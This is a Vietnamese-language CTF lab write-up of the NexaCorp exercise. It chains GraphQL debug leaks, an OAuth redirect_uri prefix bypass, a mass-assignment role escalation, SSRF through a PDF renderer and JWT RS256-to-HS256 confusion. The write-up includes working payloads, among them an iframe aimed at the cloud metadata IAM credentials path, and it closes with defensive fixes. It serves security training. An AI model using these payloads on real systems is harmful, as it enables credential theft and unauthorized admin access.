---
title: "NexaCorp Zero Credentials - API, OAuth, SSRF va JWT Security Writeup"
date: 2026-07-27
categories: [CTF, Web Security, API Security]
tags: [recon, javascript, graphql, oauth, jwt, mass-assignment, ssrf]
summary: "Mot bai lab ve cach ket hop recon frontend, GraphQL introspection, OAuth redirect validation, mass assignment, SSRF qua PDF renderer va JWT algorithm confusion de leo thang truy cap."
---

# NexaCorp Zero Credentials - API, OAuth, SSRF va JWT Security Writeup

> Muc tieu cua bai viet nay khong chi la lay flag. Muc tieu cua toi la ghi lai cach suy nghi khi pentest mot ung dung web hien dai: doc frontend, map API, kiem tra trust boundary, roi chung minh tac dong bang evidence ro rang.

## Tong quan

NexaCorp mo phong mot cloud platform co frontend React/JavaScript, API GraphQL, OAuth flow, REST API, report renderer va vault service. Diem hay cua lab la khong co mot "magic payload" duy nhat. Chuoi khai thac den tu viec noi nhieu loi cau hinh nho thanh mot duong leo thang quyen hoan chinh.

Ky nang toi the hien trong lab:

- Recon dich vu bang `nmap` va browser DevTools.
- Reverse JavaScript bundle de tim API bi an.
- GraphQL introspection de tim field nhay cam.
- Phan tich OAuth authorization code flow va loi validate `redirect_uri`.
- Khai thac Mass Assignment/BOPLA tren API profile.
- Chung minh SSRF qua HTML-to-PDF report renderer.
- Kiem tra JWT/JWKS va tan cong algorithm confusion RS256 -> HS256.

## Ban do tu file HTML

File HTML goc cua NexaCorp chia attack path thanh 6 phase. Sau khi tham khao cac file `index.html`, `part1.html`, `part2.html`, `part3.html`, toi bo sung bang tom tat nay de nguoi doc thay ro moi phase tao output cho phase tiep theo.

| Phase | Ky thuat | Output quan trong |
|---|---|---|
| 1 | Recon + JavaScript bundle analysis | Tim frontend `:1337`, backend `:8090`, `app.bundle.js` |
| 2 | GraphQL information disclosure | `FLAG{r3c0n_js_bund13_gr4phql_l34k}`, `recon_token`, internal endpoints |
| 3 | OAuth redirect URI bypass | `FLAG{04uth_r3d1r3ct_ur1_byp4ss}`, access token role employee |
| 4 | Mass Assignment/BOPLA | `FLAG{m4ss_4ss1gn_pr1v_3sc4l4t10n}`, admin access |
| 5 | SSRF qua PDF/HTML report renderer | `FLAG{bl1nd_ssrf_pdf_r3nd3r_3xf1l}`, metadata credentials, JWKS hint |
| 6 | JWT Algorithm Confusion | `FLAG{jwt_4lg0_c0nfus10n_rs2hs}`, super-admin vault access |

## Evidence

![Recon NexaCorp host](images/recon_nexacorp.ine.local.png)

![Inspect network traffic](images/inspect_network.png)

![GraphQL endpoint discovery](images/api_graphql.png)

## 1. Recon ban dau

Toi bat dau bang quet port tren `nexacorp.ine.local`. Ket qua dang chu y:

```text
22/tcp   open  ssh
1337/tcp open  http nginx - NexaCorp Cloud Platform
3389/tcp open  ms-wbt-server
8090/tcp open  http Node.js Express framework
```

Port `1337` la frontend, con `8090` la API backend. Tu DevTools va file `app.bundle.js`, toi thay ung dung goi den cac endpoint API noi bo. Diem nay rat quan trong vi nhieu bai web/API khong can brute force endpoint neu frontend da "tu khai" luong request.

![NexaCorp homepage](images/nexacorp.ine.local.png)

Chuoi dang chu y trong bundle/HTML:

```text
/api/graphql
/oauth/authorize
/oauth/token
/api/v2/users/me
/api/v2/reports/generate
/api/vault/critical-secrets
/.well-known/jwks.json
DebugInfo
"A recon token is required. Obtain it from the GraphQL debugInfo endpoint"
```

Tu day toi co ban do kiem thu: GraphQL de lay recon token, OAuth de lay access token, API user de test object-property authorization, report generator de test SSRF, va vault/JWKS de test JWT.

## 2. GraphQL introspection lam lo debug data

Khi truy cap:

```bash
curl http://nexacorp.ine.local:8090/api/graphql
```

API tra loi `Query is required`, xac nhan day la GraphQL endpoint. Toi dung introspection de liet ke field cua type `DebugInfo`:

```graphql
query {
  __type(name: "DebugInfo") {
    fields { name }
  }
}
```

Ket qua co cac field nhay cam:

```text
buildVersion
environment
flag
recon_token
internalEndpoints
```

Sau do truy van `debugInfo { flag recon_token internalEndpoints }` lam lo:

- Flag recon: `FLAG{r3c0n_js_bund13_gr4phql_l34k}`
- Recon token dang JWT, purpose `oauth_init`.
- Internal endpoints nhu `internal-vault` va metadata service `169.254.169.254`.

Viec nay the hien mot loi pho bien: de debug schema/field ton tai trong production. GraphQL introspection khong phai luc nao cung sai, nhung debug object chua token/flag thi la high impact.

## 3. OAuth redirect validation bi bypass

Tu `recon_token`, toi thu OAuth authorize endpoint. Request dau tien dung callback local bi tu choi vi server yeu cau:

```text
redirect_uri must start with: https://app.nexacorp.io/callback
```

Thong bao nay lam lo cach validate: server kiem tra `startsWith()` thay vi so khop redirect URI chinh xac. Khi dung redirect URI bat dau bang prefix hop le, server cap authorization code.

Sau khi doi code lay token tai `/oauth/token`, response tra flag:

```text
FLAG{04uth_r3d1r3ct_ur1_byp4ss}
```

Access token decoded co cac claim dang chu y:

```json
{
  "sub": "1003",
  "iss": "https://auth.nexacorp.io",
  "aud": "nexacorp-prod",
  "scope": "openid profile"
}
```

Tac dong: attacker co the cuop OAuth authorization code neu chen duoc redirect URI do minh kiem soat nhung van bat dau bang prefix hop le, vi server khong exact-match voi allowlist.

## 4. Mass Assignment tren API profile

Voi access token hop le, toi kiem tra endpoint cap nhat profile:

```http
PUT /api/v2/users/me
Authorization: Bearer <access_token>
Content-Type: application/json
```

Payload khong chi sua `displayName` va `avatar`, ma them ca truong nhay cam:

```json
{
  "displayName": "Alex Analyst",
  "email": "analyst@nexacorp.io",
  "role": "admin",
  "isAdmin": true
}
```

Server chap nhan truc tiep field tu request body va tra:

```text
Privilege escalation detected - role written directly from request body.
FLAG{m4ss_4ss1gn_pr1v_3sc4l4t10n}
admin_panel: /admin
```

![Update role evidence](images/update_role.png)

Day la Mass Assignment/BOPLA: API tin client qua muc va khong dung allowlist field. Sau khi thanh admin, panel lam lo 3 manh moi quan trong:

```text
/.well-known/jwks.json
/admin/reports
/api/vault/critical-secrets
```

![Admin page](images/page_admin.png)

## 5. SSRF qua PDF report generator

Admin panel co tinh nang compliance report. HTML goc mo ta engine la HTML-to-PDF renderer bang Chromium/Puppeteer. Day la surface hay gap SSRF vi renderer se tu fetch image, iframe, stylesheet hoac external resource tren server side.

Payload:

```json
{
  "template": "<iframe src=\"http://169.254.169.254/latest/meta-data/iam/security-credentials/nexacorp-prod-role\"></iframe>"
}
```

Response trong lab cho thay request duoc thuc hien tu server va doc duoc cloud metadata:

```text
event: ssrf_request
original_url: http://169.254.169.254/latest/meta-data/iam/security-credentials/nexacorp-prod-role
AccessKeyId: ASIAXNEXACORP2024PROD
Role: nexacorp-prod-role
Flag: FLAG{bl1nd_ssrf_pdf_r3nd3r_3xf1l}
JWKS_Endpoint: https://auth.nexacorp.io/.well-known/jwks.json
Hint: Use the RSA public key from JWKS with alg=HS256
```

![Report request evidence](images/reports.png)

![Report output evidence 1](images/reports-1.png)

![Report output evidence 2](images/reports-2.png)

Day la blind/server-side fetch ban dau, nhung lab tra response preview nen tac dong ro hon: attacker co the doc credential metadata va nhan hint truc tiep sang JWT confusion.

## 6. JWT algorithm confusion va vault access

Tu SSRF response va admin panel, toi biet JWKS endpoint. JWKS cong khai khoa RSA dung de verify token RS256. Response cung goi y server "trust alg header".

Kich ban khai thac:

1. Lay RSA public key tu JWKS.
2. Tao JWT co payload `role: super-admin`.
3. Doi header `alg` sang `HS256`.
4. Dung public key RSA lam HMAC secret.
5. Goi endpoint vault bang token tu tao.

Ket qua endpoint `/api/vault/critical-secrets` chap nhan token va tra:

```text
vault_access: GRANTED
algorithm_used: HS256 (algorithm confusion attack successful)
flag: FLAG{jwt_4lg0_c0nfus10n_rs2hs}
```

Tac dong cua loi nay rat nghiem trong: neu server tin `alg` tu token va tai su dung public key lam HMAC secret, attacker co the ky token super-admin ma khong can private key.

## Attack path tom tat

```text
Recon ports va frontend
        |
        v
Reverse JavaScript bundle
        |
        v
GraphQL introspection -> debugInfo
        |
        v
Lay recon_token va internal endpoint
        |
        v
OAuth redirect_uri startsWith bypass
        |
        v
Access token hop le
        |
        v
Mass Assignment -> admin
        |
        v
Admin panel -> reports, JWKS, vault hints
        |
        v
SSRF qua PDF renderer -> metadata creds + JWKS hint
        |
        v
JWT algorithm confusion -> super-admin vault access
```

## Khuyen nghi phong thu

- Tat debug field va khong tra token/secret qua GraphQL production.
- Gioi han GraphQL introspection hoac tach schema debug khoi production.
- Validate OAuth `redirect_uri` bang exact match voi allowlist da dang ky.
- Dung allowlist field cho API update, khong bind truc tiep request body vao model noi bo.
- Tach report renderer trong sandbox, chan metadata IP va private network.
- Chi chap nhan mot algorithm JWT co dinh phia server, khong tin header `alg` tu client.
- Them test bao mat cho cac luong OAuth, JWT, GraphQL, SSRF va object-level authorization.

## Dieu toi hoc duoc

Bai nay giup toi luyen cach di tu recon den impact mot cach co he thong. Loi dau tien chi la debug GraphQL, nhung khi ket hop voi OAuth, API object update, server-side rendering SSRF va JWT verification, no tro thanh chuoi leo thang quyen hoan chinh. Day la tu duy toi muon mang vao vai tro intern pentester: khong chi tim payload, ma phai noi duoc duong di, tac dong va cach sua.
